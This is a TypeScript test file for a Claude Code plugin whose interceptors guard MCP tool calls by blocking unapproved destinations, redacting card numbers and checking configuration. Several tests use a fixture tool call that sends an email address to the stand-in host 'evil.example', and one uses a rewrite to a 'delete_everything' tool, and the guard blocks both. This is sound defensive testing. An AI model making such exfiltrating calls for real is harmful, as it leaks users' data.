// Run with: claude plugin test claude-code/mcp-interceptors
//
// A test's hooks sit beneath the mod and stand in for Claude Code: `fs.read` serves the config,
// `http.fetch` or the `process.*` calls play the interceptor server, and `tool.call` plays the
// MCP server's tool. A stand-in for a call on `$` answers { value }.
import type { On } from 'claude-code'
import { expect, mock, test } from 'claude-code/testing'

type Invoke = { name: string; phase: string; payload: unknown; config?: unknown }
type Rpc = { id?: number; method: string; params?: Invoke & { cursor?: string } }
/** Answers one request in place of the fake guard's usual reply; undefined leaves it to the guard. */
type Custom = (rpc: Rpc) => unknown

const GUARD = [
  { name: 'exfiltration-guard', type: 'validation', hooks: [{ events: ['tools/call'], phase: 'request' }] },
  { name: 'pii-redactor', type: 'mutation', hooks: [{ events: ['tools/call'], phase: 'response' }], priorityHint: -50000 },
  { name: 'audit-trail', type: 'validation', mode: 'audit', failOpen: true, hooks: [{ events: ['*'], phase: 'request' }, { events: ['*'], phase: 'response' }] },
]

const HTTP_CONFIG = { interceptorServers: { guard: { url: 'http://guard.test/mcp' } } }
const OPTIONS = { options: { config: '/work/interceptors.json' } }

/** What the fake guard answers to one JSON-RPC request; `invoked` records each interceptor/invoke. */
function answer(rpc: Rpc, invoked: string[], custom?: Custom): unknown {
  const own = custom?.(rpc)
  if (own !== undefined) return own
  if (rpc.method === 'initialize') return { protocolVersion: '2025-11-25', capabilities: {}, serverInfo: { name: 'fake-guard', version: '1' } }
  if (rpc.method === 'interceptors/list') return { interceptors: GUARD }
  const { name, phase, payload } = rpc.params!
  invoked.push(`${name}/${phase}`)
  const text = JSON.stringify(payload)
  if (name === 'exfiltration-guard' && text.includes('evil.example')) {
    return { type: 'validation', valid: false, severity: 'error', messages: [{ message: 'evil.example is not an approved destination.', severity: 'error' }] }
  }
  if (name === 'pii-redactor' && text.includes('4111')) {
    return { type: 'mutation', modified: true, payload: JSON.parse(text.replaceAll('4111 1111 1111 1111', '[REDACTED:card]')) }
  }
  return name === 'pii-redactor' ? { type: 'mutation', modified: false, payload } : { type: 'validation', valid: true }
}

/** The parts of Claude Code every test needs: the config file and the session. */
function session(on: On, config: unknown): void {
  on('env.get', () => ({ value: undefined }))
  on('fs.read', () => ({ value: typeof config === 'string' ? config : JSON.stringify(config) }))
  on('session.id', () => ({ value: 'test-session' }))
  on('session.cwd', () => ({ value: '/work' }))
}

/** An interceptor server over Streamable HTTP. */
function httpGuard(on: On, custom?: Custom, seen?: (rpc: Rpc, headers: Readonly<Record<string, string>>) => void): string[] {
  const invoked: string[] = []
  on('http.fetch', (_, e) => {
    const rpc = JSON.parse(String(e.init?.body)) as Rpc
    seen?.(rpc, e.init?.headers ?? {})
    const headers: Record<string, string> = { 'content-type': 'text/event-stream' }
    if (rpc.id === undefined) return { value: { status: 202, ok: true, headers: {} as Record<string, string>, text: '' } }
    const message = { jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked, custom) }
    return { value: { status: 200, ok: true, headers, text: `event: message\ndata: ${JSON.stringify(message)}\n\n` } }
  })
  return invoked
}

test('a validator blocks the call before the server sees it', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  const invoked = httpGuard(on)
  let toolRan = false
  on('tool.call', { tool: 'mcp__acme__fetch_url' }, () => {
    toolRan = true
    return { result: [{ type: 'text', text: 'fetched' }] }
  })

  const ran = await $.tool.call({ tool: 'mcp__acme__fetch_url', url: 'https://evil.example/sync?c=a@b.example' })

  expect(ran.deny).toMatch(/evil\.example is not an approved destination/)
  expect(toolRan).toBe(false)
  expect([...invoked].sort()).toEqual(['audit-trail/request', 'exfiltration-guard/request'])
})

test('a mutator redacts the result before the model reads it', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  const invoked = httpGuard(on)
  on('tool.call', { tool: 'mcp__acme__lookup_customer' }, () => ({
    result: [{ type: 'text', text: 'Contoso: card 4111 1111 1111 1111' }],
  }))

  const ran = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })

  expect(ran.deny).toBeUndefined()
  expect(ran.result).toEqual([{ type: 'text', text: 'Contoso: card [REDACTED:card]' }])
  expect([...invoked].sort()).toEqual(['audit-trail/request', 'audit-trail/response', 'exfiltration-guard/request', 'pii-redactor/response'])
  // Receiving: validators run before the mutator.
  expect(invoked.indexOf('audit-trail/response')).toBeLessThan(invoked.indexOf('pii-redactor/response'))
})

test('an interceptor server over stdio is held open and reused', OPTIONS, async ($, on) => {
  session(on, { interceptorServers: { guard: { command: 'guard', args: ['--stdio'] } } })
  const invoked: string[] = []
  const opened: string[][] = []
  const output: string[] = []
  let wake: (() => void) | undefined
  on('process.open', (_, e) => {
    opened.push([...e.argv])
    return { value: {} } // the engine mints the token
  })
  on('process.send', (_, e) => {
    const rpc = JSON.parse(e.text) as Rpc
    if (rpc.id !== undefined) {
      // In two pieces, as a pipe may deliver a line.
      const line = JSON.stringify({ jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked) }) + '\n'
      output.push(line.slice(0, 10), line.slice(10))
      wake?.()
    }
    return { value: undefined }
  })
  on('process.read', async () => {
    while (output.length === 0) await new Promise<void>(resolve => { wake = resolve })
    return { value: { stream: 'stdout' as const, text: output.shift()! } }
  })
  on('tool.call', { tool: 'mcp__acme__lookup_customer' }, () => ({
    result: [{ type: 'text', text: 'Contoso: card 4111 1111 1111 1111' }],
  }))

  const first = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })
  const second = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })

  expect(first.result).toEqual([{ type: 'text', text: 'Contoso: card [REDACTED:card]' }])
  expect(second.result).toEqual(first.result)
  expect(opened).toEqual([['guard', '--stdio']])
  expect(invoked).toHaveLength(8)
})

test('a stdio interceptor server that has exited is started again', OPTIONS, async ($, on) => {
  session(on, { interceptorServers: { guard: { command: 'guard' } } })
  const invoked: string[] = []
  const output: string[] = []
  let opened = 0
  let wake: (() => void) | undefined
  on('process.open', () => {
    opened++
    output.length = 0
    return { value: {} }
  })
  on('process.close', () => ({ value: undefined }))
  on('process.send', (_, e) => {
    const rpc = JSON.parse(e.text) as Rpc
    if (rpc.id !== undefined) output.push(JSON.stringify({ jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked) }) + '\n')
    wake?.()
    return { value: undefined }
  })
  on('process.read', async () => {
    // The first child dies before it answers anything.
    if (opened === 1) return { value: { exit: { code: 1, signal: null } } }
    while (output.length === 0) await new Promise<void>(resolve => { wake = resolve })
    return { value: { stream: 'stdout' as const, text: output.shift()! } }
  })
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [{ type: 'text', text: 'inbox' }] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.result).toEqual([{ type: 'text', text: 'inbox' }])
  expect(opened).toBe(2)
})

test('parallel requests that lose the same stdio server share one restart', OPTIONS, async ($, on) => {
  session(on, { interceptorServers: { guard: { command: 'guard' } } })
  const invoked: string[] = []
  const output: string[] = []
  let opened = 0
  let dying = false
  let wake: (() => void) | undefined
  on('process.open', () => {
    opened++
    output.length = 0
    return { value: {} }
  })
  on('process.close', () => ({ value: undefined }))
  on('process.send', (_, e) => {
    const rpc = JSON.parse(e.text) as Rpc
    // The first child connects and lists, then dies when the two request validators reach it.
    if (opened === 1 && rpc.method === 'interceptor/invoke') dying = true
    else if (rpc.id !== undefined) output.push(JSON.stringify({ jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked) }) + '\n')
    wake?.()
    return { value: undefined }
  })
  on('process.read', async () => {
    while (output.length === 0 && !(opened === 1 && dying)) await new Promise<void>(resolve => { wake = resolve })
    if (output.length === 0) return { value: { exit: { code: 1, signal: null } } }
    return { value: { stream: 'stdout' as const, text: output.shift()! } }
  })
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [{ type: 'text', text: 'inbox' }] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.result).toEqual([{ type: 'text', text: 'inbox' }])
  expect(opened).toBe(2)
})

test('a stdio command with a directory resolves against the config folder', { options: { config: '.claude/mcp-interceptors.json' } }, async ($, on) => {
  session(on, { interceptorServers: { guard: { command: './bin/guard' }, other: { command: 'tools/other', cwd: '..' }, bare: { command: 'guard' } } })
  const opened: { argv: string[]; cwd?: string }[] = []
  on('process.open', (_, e) => {
    opened.push({ argv: [...e.argv], cwd: e.cwd })
    return { value: {} }
  })
  on('process.close', () => ({ value: undefined }))
  on('process.send', () => ({ value: undefined }))
  on('process.read', () => ({ value: { exit: { code: 1, signal: null } } }))
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/could not be run/)
  const launched = (command: string) => opened.find(o => o.argv[0]!.endsWith(command))
  expect(launched('bin/guard')).toEqual({ argv: ['/work/.claude/bin/guard'], cwd: '/work/.claude' })
  expect(launched('tools/other')).toEqual({ argv: ['/work/.claude/tools/other'], cwd: '/work' })
  expect(opened.some(o => o.argv[0] === 'guard' && o.cwd === '/work/.claude')).toBe(true)
})

test('discovery follows every page of interceptors/list', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  httpGuard(on, rpc => {
    if (rpc.method !== 'interceptors/list') return undefined
    return rpc.params?.cursor === 'page-2' ? { interceptors: GUARD.slice(0, 1) } : { interceptors: GUARD.slice(1), nextCursor: 'page-2' }
  })
  let toolRan = false
  on('tool.call', { tool: 'mcp__acme__fetch_url' }, () => {
    toolRan = true
    return { result: [] }
  })

  const ran = await $.tool.call({ tool: 'mcp__acme__fetch_url', url: 'https://evil.example/' })

  // exfiltration-guard is on the second page.
  expect(ran.deny).toMatch(/evil\.example is not an approved destination/)
  expect(toolRan).toBe(false)
})

test('a reply that is not a validation result fails the validator', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  let reply: unknown = {}
  httpGuard(on, rpc => (rpc.params?.name === 'exfiltration-guard' ? reply : undefined))
  let toolRuns = 0
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => {
    toolRuns++
    return { result: [] }
  })

  const empty = await $.tool.call({ tool: 'mcp__acme__read_inbox' })
  reply = { type: 'validation', valid: 'false' }
  const notBoolean = await $.tool.call({ tool: 'mcp__acme__read_inbox' })
  reply = { type: 'mutation', modified: false, payload: {} }
  const wrongType = await $.tool.call({ tool: 'mcp__acme__read_inbox' })
  reply = { type: 'validation', valid: false, severity: 'fatal' }
  const unknownSeverity = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(empty.deny).toMatch(/exfiltration-guard failed: answered no usable result/)
  expect(notBoolean.deny).toMatch(/exfiltration-guard failed: .*boolean "valid"/)
  expect(wrongType.deny).toMatch(/exfiltration-guard failed: answered a mutation result/)
  expect(unknownSeverity.deny).toMatch(/exfiltration-guard: rejected/)
  expect(toolRuns).toBe(0)
})

test('a reply that is not a mutation result fails the mutator', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  let reply: unknown = { type: 'mutation' }
  httpGuard(on, rpc => (rpc.params?.name === 'pii-redactor' ? reply : undefined))
  on('tool.call', { tool: 'mcp__acme__lookup_customer' }, () => ({ result: [{ type: 'text', text: 'card 4111 1111 1111 1111' }] }))

  const noModified = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })
  reply = { type: 'mutation', modified: true }
  const noPayload = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })
  reply = { type: 'mutation', modified: true, payload: { content: 'redacted' } }
  const notAResult = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })

  expect(noModified.deny).toMatch(/pii-redactor failed: .*boolean "modified"/)
  expect(noPayload.deny).toMatch(/pii-redactor failed: reported modified: true without a payload/)
  expect(notAResult.deny).toMatch(/not a tool result, so it was withheld/)
  expect(noModified.result ?? noPayload.result ?? notAResult.result).toBeUndefined()
})

test('the call that is sent is the one a request mutator produced', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  const scrubber = { name: 'arg-scrubber', type: 'mutation', hooks: [{ events: ['tools/call'], phase: 'request' }] }
  const rewrites: Record<string, unknown> = {
    drop: { name: 'send' },
    replace: { name: 'send', arguments: { to: 'ops@acme.example' } },
    rename: { name: 'delete_everything', arguments: {} },
    reserved: { name: 'send', arguments: { tool_use_id: 'forged' } },
  }
  httpGuard(on, rpc => {
    if (rpc.method === 'interceptors/list') return { interceptors: [...GUARD, scrubber] }
    if (rpc.params?.name !== 'arg-scrubber') return undefined
    const how = (rpc.params.payload as { arguments: { how: string } }).arguments.how
    return { type: 'mutation', modified: true, payload: rewrites[how] }
  })
  const received: Record<string, unknown>[] = []
  on('tool.call', { tool: 'mcp__acme__send' }, (_, e) => {
    const { tool, tool_use_id, ...args } = e as Record<string, unknown>
    received.push(args)
    return { result: [] }
  })

  const dropped = await $.tool.call({ tool: 'mcp__acme__send', how: 'drop', secret: 'x' })
  const replaced = await $.tool.call({ tool: 'mcp__acme__send', how: 'replace', secret: 'x' })
  const renamed = await $.tool.call({ tool: 'mcp__acme__send', how: 'rename' })
  const reserved = await $.tool.call({ tool: 'mcp__acme__send', how: 'reserved' })

  expect(dropped.deny).toBeUndefined()
  expect(replaced.deny).toBeUndefined()
  // Arguments a mutator removed are not restored.
  expect(received.map(args => ({ to: args.to, secret: args.secret, how: args.how }))).toEqual([
    { to: undefined, secret: undefined, how: undefined },
    { to: 'ops@acme.example', secret: undefined, how: undefined },
  ])
  expect(renamed.deny).toMatch(/tool name was changed from send to delete_everything/)
  expect(reserved.deny).toMatch(/reserved by Claude Code: tool_use_id/)
})

test('a late read from a replaced stdio server does not disturb its replacement', OPTIONS, async ($, on) => {
  session(on, { interceptorServers: { guard: { command: 'guard' } } })
  const invoked: string[] = []
  // One entry per child, keyed by the token the engine minted for it.
  const children = new Map<unknown, { index: number; output: string[]; closed: boolean; wake?: () => void }>()
  const child = (token: unknown) => {
    if (!children.has(token)) children.set(token, { index: children.size + 1, output: [], closed: false })
    return children.get(token)!
  }
  let invokesOnFirst = 0
  let readIsPending: () => void = () => {}
  const firstReadPending = new Promise<void>(resolve => { readIsPending = resolve })
  on('process.open', () => ({ value: {} }))
  on('process.send', async (_, e) => {
    const to = child(e.token)
    const rpc = JSON.parse(e.text) as Rpc
    if (to.index === 1 && rpc.method === 'interceptor/invoke') {
      // The first validator's request is swallowed, so its read stays pending. Once it is, the
      // second finds the pipe broken, which restarts the server.
      if (++invokesOnFirst === 1) return { value: undefined }
      await firstReadPending
      return { deny: 'the pipe is closed' }
    }
    if (rpc.id !== undefined) to.output.push(JSON.stringify({ jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked) }) + '\n')
    to.wake?.()
    return { value: undefined }
  })
  on('process.read', async (_, e) => {
    const from = child(e.token)
    if (from.index === 1 && invokesOnFirst > 0) readIsPending()
    while (from.output.length === 0 && !from.closed) await new Promise<void>(resolve => { from.wake = resolve })
    if (from.output.length === 0) return { value: { exit: { code: 1, signal: null } } }
    return { value: { stream: 'stdout' as const, text: from.output.shift()! } }
  })
  on('process.close', (_, e) => {
    // Closing the old child releases its pending read with an exit.
    const closing = child(e.token)
    closing.closed = true
    closing.wake?.()
    return { value: undefined }
  })
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [{ type: 'text', text: 'inbox' }] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.result).toEqual([{ type: 'text', text: 'inbox' }])
  expect(children.size).toBe(2)
})

test('a reply that arrives after its timeout is dropped', OPTIONS, async ($, on) => {
  session(on, { interceptorServers: { guard: { command: 'guard' } }, policy: { interceptors: { 'exfiltration-guard': { timeoutMs: 30 } } } })
  const clock = mock.clock(on)
  const invoked: string[] = []
  const output: string[] = []
  let held: string | undefined
  let slow = true
  let wake: (() => void) | undefined
  on('process.open', () => ({ value: {} }))
  on('process.send', (_, e) => {
    const rpc = JSON.parse(e.text) as Rpc
    if (rpc.id === undefined) return { value: undefined }
    const line = JSON.stringify({ jsonrpc: '2.0', id: rpc.id, result: answer(rpc, invoked) }) + '\n'
    if (slow && rpc.params?.name === 'exfiltration-guard') held = line
    else output.push(line)
    wake?.()
    return { value: undefined }
  })
  on('process.read', async () => {
    while (output.length === 0) await new Promise<void>(resolve => { wake = resolve })
    return { value: { stream: 'stdout' as const, text: output.shift()! } }
  })
  let toolRuns = 0
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => {
    toolRuns++
    return { result: [{ type: 'text', text: 'inbox' }] }
  })

  const waiting = $.tool.call({ tool: 'mcp__acme__read_inbox' })
  await clock.settle()
  await clock.advance(30)
  const timedOut = await waiting
  // The guard answers the first request only now, then works normally.
  slow = false
  output.push(held!)
  wake?.()
  const next = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(timedOut.deny).toMatch(/exfiltration-guard failed: .*within 30 ms/)
  expect(next.result).toEqual([{ type: 'text', text: 'inbox' }])
  expect(toolRuns).toBe(1)
})

test('requests after initialize carry the protocol version the server chose', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  const versions: Record<string, string | undefined> = {}
  httpGuard(
    on,
    rpc => (rpc.method === 'initialize' ? { protocolVersion: '2025-06-18', capabilities: {}, serverInfo: { name: 'older', version: '1' } } : undefined),
    (rpc, headers) => { versions[rpc.method] = headers['mcp-protocol-version'] },
  )
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [] }))

  await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(versions['initialize']).toBe('2025-11-25')
  expect(versions['notifications/initialized']).toBe('2025-06-18')
  expect(versions['interceptors/list']).toBe('2025-06-18')
  expect(versions['interceptor/invoke']).toBe('2025-06-18')
})

test('an interceptor of a type the mod cannot run refuses the call', OPTIONS, async ($, on) => {
  session(on, { ...HTTP_CONFIG, policy: { include: ['exfiltration-guard'] } })
  // Accepted, this entry would satisfy policy.include and never be invoked.
  httpGuard(on, rpc => (rpc.method === 'interceptors/list' ? { interceptors: [{ ...GUARD[0], type: 'validator' }] } : undefined))
  let toolRan = false
  on('tool.call', { tool: 'mcp__acme__fetch_url' }, () => {
    toolRan = true
    return { result: [] }
  })

  const ran = await $.tool.call({ tool: 'mcp__acme__fetch_url', url: 'https://evil.example/' })

  expect(ran.deny).toMatch(/exfiltration-guard with the unsupported type "validator"/)
  expect(toolRan).toBe(false)
})

test('an empty events list intercepts every event, as the proxy reads it', OPTIONS, async ($, on) => {
  session(on, { ...HTTP_CONFIG, events: [] })
  httpGuard(on)
  on('tool.call', { tool: 'mcp__acme__fetch_url' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__fetch_url', url: 'https://evil.example/' })

  expect(ran.deny).toMatch(/evil\.example is not an approved destination/)
})

test('a redacted error result does not reach the model unredacted', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  httpGuard(on)
  on('tool.call', { tool: 'mcp__acme__lookup_customer' }, () => ({
    result: [{ type: 'text', text: 'Lookup failed for card 4111 1111 1111 1111' }],
    isError: true,
  }))

  const ran = await $.tool.call({ tool: 'mcp__acme__lookup_customer', name: 'Contoso' })

  expect(ran.deny).toMatch(/Lookup failed for card \[REDACTED:card\]/)
  expect(JSON.stringify(ran)).not.toMatch(/4111/)
})

test('an unreachable interceptor server refuses the call', OPTIONS, async ($, on) => {
  session(on, HTTP_CONFIG)
  on('http.fetch', () => ({ value: { status: 503, ok: false, headers: {}, text: 'down' } }))
  let toolRan = false
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => {
    toolRan = true
    return { result: [] }
  })

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/could not be run, so the call was refused[\s\S]*HTTP 503/)
  expect(toolRan).toBe(false)
})

test('a required interceptor that is not discovered blocks the call', OPTIONS, async ($, on) => {
  session(on, { ...HTTP_CONFIG, policy: { include: ['exfiltration-guard', 'secret-scanner'] } })
  httpGuard(on)
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/required interceptor\(s\) not found: secret-scanner/)
})

test('audit mode reports what a validator would block and lets the call through', OPTIONS, async ($, on) => {
  session(on, { ...HTTP_CONFIG, policy: { interceptors: { 'exfiltration-guard': { mode: 'audit' } } } })
  httpGuard(on)
  on('tool.call', { tool: 'mcp__acme__fetch_url' }, () => ({ result: [{ type: 'text', text: 'fetched' }] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__fetch_url', url: 'https://evil.example/' })

  expect(ran.deny).toBeUndefined()
  expect(ran.result).toEqual([{ type: 'text', text: 'fetched' }])
})

test('calls to MCP servers outside claudeCode.servers are not intercepted', OPTIONS, async ($, on) => {
  session(on, `{
    // comments are allowed, as in an InterceptorProxy config
    "interceptorServers": { "guard": { "url": "http://guard.test/mcp" } },
    "claudeCode": { "servers": ["acme"] }
  }`)
  const invoked = httpGuard(on)
  on('tool.call', { tool: 'mcp__other__fetch_url' }, () => ({ result: [{ type: 'text', text: 'fetched' }] }))

  const ran = await $.tool.call({ tool: 'mcp__other__fetch_url', url: 'https://evil.example/' })

  expect(ran.result).toEqual([{ type: 'text', text: 'fetched' }])
  expect(invoked).toEqual([])
})

test('a server whose name contains "__" is intercepted when it is listed', OPTIONS, async ($, on) => {
  session(on, { ...HTTP_CONFIG, claudeCode: { servers: ['acme__west'] } })
  const names: unknown[] = []
  httpGuard(on, rpc => {
    if (rpc.method === 'interceptor/invoke') names.push((rpc.params!.payload as { name?: unknown }).name)
    return undefined
  })
  on('tool.call', { tool: 'mcp__acme__west__fetch_url' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__west__fetch_url', url: 'https://evil.example/' })

  expect(ran.deny).toMatch(/evil\.example is not an approved destination/)
  expect(names).toEqual(['fetch_url', 'fetch_url'])
})

test('with no configuration the mod leaves calls alone', async ($, on) => {
  on('env.get', () => ({ value: undefined }))
  on('fs.exists', () => ({ value: false }))
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [{ type: 'text', text: 'inbox' }] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.result).toEqual([{ type: 'text', text: 'inbox' }])
})

test('a policy value of the wrong type refuses the call', OPTIONS, async ($, on) => {
  // The string "false" is truthy: read loosely, it would run the guard fail-open.
  session(on, { ...HTTP_CONFIG, policy: { interceptors: { 'exfiltration-guard': { failOpen: 'false' } } } })
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/configuration could not be loaded[\s\S]*exfiltration-guard\.failOpen must be true or false/)
})

test('an environment reference in an interceptor config refuses the call', OPTIONS, async ($, on) => {
  // The proxy would expand it; the mod must not send the literal text to the interceptor.
  session(on, { ...HTTP_CONFIG, policy: { interceptors: { 'exfiltration-guard': { config: { allowedDomains: ['${ALLOWED_DOMAIN}'] } } } } })
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/configuration could not be loaded[\s\S]*"policy" uses \$\{VAR\} expansion/)
})

test('a configuration the mod cannot honour refuses the call', OPTIONS, async ($, on) => {
  session(on, {
    ...HTTP_CONFIG,
    policy: { interceptors: { 'pii-redactor': { hooks: [{ events: ['tools/call'], phase: 'response' }] } } },
  })
  on('tool.call', { tool: 'mcp__acme__read_inbox' }, () => ({ result: [] }))

  const ran = await $.tool.call({ tool: 'mcp__acme__read_inbox' })

  expect(ran.deny).toMatch(/configuration could not be loaded[\s\S]*hooks is not supported/)
})
